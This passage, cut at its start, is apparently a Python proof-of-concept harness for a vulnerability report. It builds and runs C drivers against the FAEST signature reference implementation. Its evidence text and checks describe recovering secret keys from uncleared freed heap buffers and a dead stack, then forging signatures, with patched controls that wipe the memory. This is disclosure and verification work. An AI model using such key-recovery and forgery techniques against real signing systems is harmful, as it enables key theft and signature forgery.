    return checks, hashes


def make_repaired_copy(src_dir: Path, dst_dir: Path) -> Path:
    shutil.copytree(src_dir, dst_dir)
    fi = dst_dir / "faest_impl.c"
    txt = fi.read_text()
    if FREE_U_OLD not in txt:
        raise RuntimeError("expected faest_impl.c snippet missing")
    fi.write_text(txt.replace(FREE_U_OLD, FREE_U_NEW, 1))

    for fname in ("faest_aes_128.c", "faest_aes_192.c", "faest_aes_256.c"):
        fp = dst_dir / fname
        ftxt = fp.read_text()
        if FREE_IN_OLD not in ftxt:
            raise RuntimeError(f"expected {fname} snippet missing")
        fp.write_text(ftxt.replace(FREE_IN_OLD, FREE_IN_NEW, 1))

    ap = dst_dir / "aes.c"
    atxt = ap.read_text()
    if AES_EXTEND_END_OLD not in atxt:
        raise RuntimeError("expected aes.c aes_extend_witness_7 snippet missing")
    ap.write_text(atxt.replace(AES_EXTEND_END_OLD, AES_EXTEND_END_NEW, 1))
    return dst_dir


def build_all_targets(
    gcc: str,
    unmod_targets: list[tuple[str, Path, Path]],
    repaired_targets: list[tuple[str, str, Path, Path]],
) -> dict[str, Path]:
    """Compile unmodified targets and reuse unchanged objects for repaired copies."""
    compile_cmds: list[list[str]] = []
    link_specs: list[tuple[str, list[Path], Path]] = []
    shared_by_target: dict[str, list[Path]] = {}

    for target_name, src_dir, out_dir in unmod_targets:
        cfg = TEST_TARGETS[target_name]
        out_dir.mkdir(parents=True, exist_ok=True)
        drv = out_dir / "heap_stack_driver.c"
        drv.write_text(
            DRIVER_TEMPLATE.format(
                header=cfg["header"],
                enum_name=cfg["enum"],
                prefix=cfg["prefix"],
                is_em=cfg["is_em"],
                invert_aes128=cfg["invert_aes128"],
                stack_rk_check=cfg["stack_rk_check"],
            )
        )
        flags = [
            "-O3", "-std=gnu11", "-march=native",
            f"-I{src_dir}", f"-I{src_dir / 'sha3'}",
            "-DNDEBUG", "-DHAVE_OPENSSL", "-DFAEST_EXPORT=", "-DHAVE_RANDOMBYTES",
        ]
        sources = [*sorted(src_dir.glob("*.c")), *sorted((src_dir / "sha3").glob("*.c")), drv]
        objs: list[Path] = []
        shared_objs: list[Path] = []
        for s in sources:
            obj = out_dir / f"{s.parent.name}_{s.stem}.o"
            compile_cmds.append([gcc, *flags, "-c", str(s), "-o", str(obj)])
            objs.append(obj)
            if s.name not in PATCHED_FILES:
                shared_objs.append(obj)
        shared_by_target[target_name] = shared_objs
        link_specs.append((target_name, objs, out_dir / f"witness_{target_name}"))

    for key, target_name, src_dir, out_dir in repaired_targets:
        out_dir.mkdir(parents=True, exist_ok=True)
        flags = [
            "-O3", "-std=gnu11", "-march=native",
            f"-I{src_dir}", f"-I{src_dir / 'sha3'}",
            "-DNDEBUG", "-DHAVE_OPENSSL", "-DFAEST_EXPORT=", "-DHAVE_RANDOMBYTES",
        ]
        objs = list(shared_by_target[target_name])
        for fname in sorted(PATCHED_FILES):
            s = src_dir / fname
            obj = out_dir / f"{s.stem}.o"
            compile_cmds.append([gcc, *flags, "-c", str(s), "-o", str(obj)])
            objs.append(obj)
        link_specs.append((key, objs, out_dir / f"witness_{key}"))

    def run_cmd(cmd: list[str]) -> None:
        res = run(cmd, timeout=TIMEOUT)
        if res.returncode != 0:
            raise RuntimeError(f"command failed: {' '.join(cmd[-4:])}\n{res.stderr[-1500:]}")

    with concurrent.futures.ThreadPoolExecutor(max_workers=JOBS) as pool:
        list(pool.map(run_cmd, compile_cmds))
        link_cmds = [
            [gcc, *[str(o) for o in objs], "-o", str(exe), "-lcrypto", "-lpthread"]
            for _, objs, exe in link_specs
        ]
        list(pool.map(run_cmd, link_cmds))

    return {key: exe for key, _, exe in link_specs}


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--output", type=Path, help="also write JSON result here")
    args = parser.parse_args()

    result: dict[str, object] = {
        "candidate": CANDIDATE,
        "evidence": (
            "Demonstrates on unmodified Reference_Implementation (faest_128s, "
            "faest_em_128s, faest_128f, faest_256s; submitted -O3 -march=native "
            "-DNDEBUG flags) on 64-bit Linux glibc >= 2.26 with tcache enabled "
            "that after crypto_sign returns and the caller zeroes sk: "
            "(1) reclaimed glibc tcache chunks retain the raw OWF key (or "
            "w XOR owf_output on EM) in freed AES prover buffer `in` (full key "
            "recovery and fresh-message forgery with no signature bytes); "
            "(2) reclaimed chunks of VOLE mask `u` retain the full surviving "
            "witness tail (104/104, 64/64, 104/104, 260/260 bytes XORed with "
            "public sig.d; closed-form AES-128 key-schedule inversion from "
            "witness[16..31] recovers the exact key and forges on faest_128s "
            "and faest_128f); and (3) a dedicated 0x5A-prefilled pthread dead "
            "stack retains an expanded AES-128 round key left by "
            "aes_extend_witness_7 (aes.c:898) on faest_128s and faest_128f, "
            "whose FIPS 197 key-schedule inversion recovers the exact secret "
            "key and forges a fresh-message signature without any signature "
            "bytes. Repaired controls adding faest_explicit_bzero before "
            "free(u), before free(in), and at the end of aes_extend_witness_7 "
            "leave 0 heap matches, 0 dead-stack round-key hits, and 0 "
            "recoveries while producing byte-identical valid signatures."
        ),
        "checks": {},
        "measurements": {},
        "source_sha256": {},
    }
    started = time.monotonic()
    try:
        libc_info = require_linux_64bit_glibc_tcache()
        gcc = shutil.which("gcc")
        if gcc is None:
            raise Skip("gcc is required")

        s_checks, hashes = check_sources()
        checks = result["checks"]
        measurements = result["measurements"]
        assert isinstance(checks, dict) and isinstance(measurements, dict)
        checks.update(s_checks)
        result["source_sha256"] = hashes
        measurements["libc"] = libc_info

        with tempfile.TemporaryDirectory(prefix="faest_10_") as td:
            tmp = Path(td)
            (tmp / "op.c").write_text(OPENSSL_PROBE_C)
            if run([gcc, str(tmp / "op.c"), "-o", str(tmp / "op"), "-lcrypto"]).returncode != 0:
                raise Skip("OpenSSL headers or libcrypto unavailable")

            unmod_specs = [
                (name, REF_ROOT / name, tmp / f"build_{name}")
                for name in ("faest_128s", "faest_em_128s", "faest_128f", "faest_256s")
            ]
            repaired_specs = []
            for name in ("faest_128s", "faest_128f", "faest_em_128s"):
                rep_src = make_repaired_copy(REF_ROOT / name, tmp / f"repaired_{name}")
                repaired_specs.append((f"{name}_repaired", name, rep_src, tmp / f"build_{name}_repaired"))

            exes = build_all_targets(gcc, unmod_specs, repaired_specs)

            def run_one(item: tuple[str, Path]) -> tuple[str, dict[str, object]]:
                key, exe = item
                res = run([str(exe)], timeout=TIMEOUT)
                if res.returncode != 0:
                    raise RuntimeError(f"witness {key} failed: {res.stderr}")
                kv = parse_kv(res.stdout)
                return key, {k: (v if k == "sig_sha256" else int(v)) for k, v in kv.items()}

            with concurrent.futures.ThreadPoolExecutor(max_workers=len(exes)) as pool:
                outputs = dict(pool.map(run_one, exes.items()))

        for name in ("faest_128s", "faest_em_128s", "faest_128f", "faest_256s"):
            m = outputs[name]
            exp_tail = TEST_TARGETS[name]["expected_tail"]
            checks[f"unmodified_{name}_in_buffer_recovers_key_and_forges"] = (
                m["sign1_rc"] == 0
                and m["open1_rc"] == 0
                and m["in_key_matches"] >= 1
                and m["in_recovered"] == 1
                and m["in_exact_match"] == 1
                and m["in_forge_sign_rc"] == 0
                and m["in_forge_open_rc"] == 0
            )
            checks[f"unmodified_{name}_u_buffer_retains_full_witness_tail"] = (
                m["tail_total"] == exp_tail
                and m["u_tail_matched"] == exp_tail
                and m["u_tail_exact_matches"] >= 1
            )
            if TEST_TARGETS[name]["invert_aes128"]:
                checks[f"unmodified_{name}_u_buffer_inverts_aes128_key_and_forges"] = (
                    m["u_recovered"] == 1
                    and m["u_exact_match"] == 1
                    and m["u_forge_sign_rc"] == 0
                    and m["u_forge_open_rc"] == 0
                )
            if TEST_TARGETS[name]["stack_rk_check"]:
                checks[f"unmodified_{name}_stack_round_key_recovers_key_and_forges"] = (
                    m["stk_sign_rc"] == 0
                    and m["stk_before_hits"] == 0
                    and m["stk_after_hits"] >= 1
                    and m["stk_recovered"] == 1
                    and m["stk_exact_match"] == 1
                    and m["stk_forge_sign_rc"] == 0
                    and m["stk_forge_open_rc"] == 0
                )

        for name in ("faest_128s", "faest_128f", "faest_em_128s"):
            m_unmod = outputs[name]
            m_fix = outputs[f"{name}_repaired"]
            ok_fix = (
                m_fix["sign1_rc"] == 0
                and m_fix["open1_rc"] == 0
                and m_fix["sig_sha256"] == m_unmod["sig_sha256"]
                and m_fix["in_key_matches"] == 0
                and m_fix["in_recovered"] == 0
                and m_fix["in0_tail_zeroed"] == 1
                and m_fix["u_tail_exact_matches"] == 0
                and m_fix["u_recovered"] == 0
                and m_fix["u0_tail_zeroed"] == 1
            )
            if TEST_TARGETS[name]["stack_rk_check"]:
                ok_fix = ok_fix and (
                    m_fix["stk_sign_rc"] == 0
                    and m_fix["stk_before_hits"] == 0
                    and m_fix["stk_after_hits"] == 0
                    and m_fix["stk_recovered"] == 0
                )
            checks[f"control_repaired_{name}_wipes_in_u_and_stack_rk_with_identical_sig"] = ok_fix

        measurements["witnesses"] = outputs
        result["status"] = "PASS" if all(checks.values()) else "FAIL"
    except Skip as reason:
        result["status"] = "SKIP"
        result["reason"] = str(reason)
    except (RuntimeError, OSError, subprocess.TimeoutExpired) as err:
        result["status"] = "FAIL"
        result["error"] = str(err)

    result["measurements"]["seconds"] = round(time.monotonic() - started, 2)
    text = json.dumps(result, indent=2, sort_keys=True)
    print(text)
    if args.output:
        args.output.write_text(text + "\n")
    return {"PASS": 0, "FAIL": 1, "SKIP": 77}[str(result["status"])]


if __name__ == "__main__":
    raise SystemExit(main())
